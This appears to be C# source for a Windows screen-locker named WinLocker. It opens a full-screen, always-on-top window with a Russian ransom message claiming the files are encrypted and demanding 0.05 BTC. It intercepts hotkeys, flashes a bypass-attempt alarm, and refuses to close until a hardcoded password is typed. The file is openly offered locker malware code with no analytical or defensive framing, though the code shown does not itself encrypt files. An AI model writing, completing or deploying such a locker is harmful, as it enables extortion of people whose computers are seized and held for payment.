using System;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Windows.Forms;

namespace WinLocker;

class LockerForm : Form
{
    readonly TextBox _input;
    readonly Label   _warn;
    readonly string  _host = Environment.MachineName;

    [DllImport("user32.dll")] static extern bool BlockInput(bool fBlock);

    public LockerForm()
    {
        FormBorderStyle = FormBorderStyle.None;
        WindowState     = FormWindowState.Maximized;
        TopMost         = true;
        BackColor       = Color.FromArgb(0, 51, 153);
        ShowInTaskbar   = false;
        StartPosition   = FormStartPosition.Manual;
        Bounds          = Screen.PrimaryScreen.Bounds;
        KeyPreview      = true;

        var center = new TableLayoutPanel
        {
            Dock            = DockStyle.Fill,
            ColumnCount     = 1,
            RowCount        = 5,
            BackColor       = Color.FromArgb(0, 51, 153),
        };
        center.RowStyles.Add(new RowStyle(SizeType.Percent, 22));
        center.RowStyles.Add(new RowStyle(SizeType.AutoSize));
        center.RowStyles.Add(new RowStyle(SizeType.AutoSize));
        center.RowStyles.Add(new RowStyle(SizeType.AutoSize));
        center.RowStyles.Add(new RowStyle(SizeType.Percent, 22));

        var title = new Label
        {
            Text      = "ВАША СИСТЕМА ЗАШИФРОВАНА",
            ForeColor = Color.White,
            Font      = new Font("Consolas", 34, FontStyle.Bold),
            AutoSize  = true,
            Anchor    = AnchorStyles.None,
            TextAlign = ContentAlignment.MiddleCenter,
            Padding   = new Padding(20)
        };
        var titleBox = Border(title);

        var ransom = new Label
        {
            Text      = "Все файлы зашифрованы.\r\n" +
                        "Для восстановления переведите 0.05 BTC и введите пароль ниже.\r\n" +
                        "BTC: bc1q-example-example-example",
            ForeColor = Color.White,
            Font      = new Font("Consolas", 14, FontStyle.Regular),
            AutoSize  = true,
            Anchor    = AnchorStyles.None,
            TextAlign = ContentAlignment.MiddleCenter
        };

        _input = new TextBox
        {
            Width      = 420,
            Font       = new Font("Consolas", 18),
            PasswordChar = '●',
            TextAlign  = HorizontalAlignment.Center,
            Anchor     = AnchorStyles.None,
            BackColor  = Color.Black,
            ForeColor  = Color.White,
            BorderStyle = BorderStyle.FixedSingle
        };
        _input.KeyDown += OnKey;

        _warn = new Label
        {
            Text      = "",
            ForeColor = Color.Yellow,
            Font      = new Font("Consolas", 16, FontStyle.Bold),
            AutoSize  = true,
            Anchor    = AnchorStyles.None,
            Visible   = false
        };

        center.Controls.Add(new Label(), 0, 0);
        center.Controls.Add(titleBox,    0, 1);
        center.Controls.Add(ransom,      0, 2);
        center.Controls.Add(_input,      0, 3);
        center.Controls.Add(_warn,       0, 4);

        Controls.Add(center);

        var bottom = new Label
        {
            Text      = _host,
            ForeColor = Color.White,
            Font      = new Font("Consolas", 12),
            Dock      = DockStyle.Bottom,
            Height    = 40,
            TextAlign = ContentAlignment.MiddleCenter
        };
        Controls.Add(bottom);

        Shown += (_, _) =>
        {
            TopMost = true;
            Activate();
            _input.Focus();
            BlockInput(false); // leave input on so password types; hotkeys still intercepted
        };
    }

    static Control Border(Control inner)
    {
        var p = new Panel
        {
            AutoSize      = true,
            BackColor     = Color.Transparent,
            Padding       = new Padding(2)
        };
        inner.Dock = DockStyle.Fill;
        p.Controls.Add(inner);
        p.Paint += (s, e) =>
        {
            var pen = new Pen(Color.White, 3);
            e.Graphics.DrawRectangle(pen,
                1, 1,
                ((Panel)s).Width - 3,
                ((Panel)s).Height - 3);
            pen.Dispose();
        };
        return p;
    }

    // swallow ALL hotkeys, raise alarm
    protected override bool ProcessCmdKey(ref Message msg, Keys keyData)
    {
        // Enter inside textbox -> check password
        if (keyData == Keys.Enter && _input.Focused)
            return false;

        // alphanumeric typed into textbox -> allow
        var kc = keyData & Keys.KeyCode;
        if (_input.Focused &&
            (char.IsLetterOrDigit((char)kc) || kc == Keys.Back || kc == Keys.Enter))
            return false;

        Alarm();
        return true;
    }

    void OnKey(object sender, KeyEventArgs e)
    {
        if (e.KeyCode == Keys.Enter)
        {
            e.SuppressKeyPress = true;
            if (_input.Text == Program.PASSWORD)
            {
                Close();
            }
            else
            {
                _input.Clear();
                Alarm();
            }
        }
    }

    void Alarm()
    {
        _warn.Visible = true;
        _warn.Text    = "ОБНАРУЖЕНА ПОПЫТКА ОБХОДА СИСТЕМЫ!";
        _input.Enabled = false;
        // any key dismisses
        KeyDown += (_, _) =>
        {
            _warn.Visible  = false;
            _input.Enabled = true;
            _input.Focus();
        };
    }

    protected override void OnFormClosing(FormClosingEventArgs e)
    {
        if (_input.Text != Program.PASSWORD) e.Cancel = true;
        base.OnFormClosing(e);
    }
}
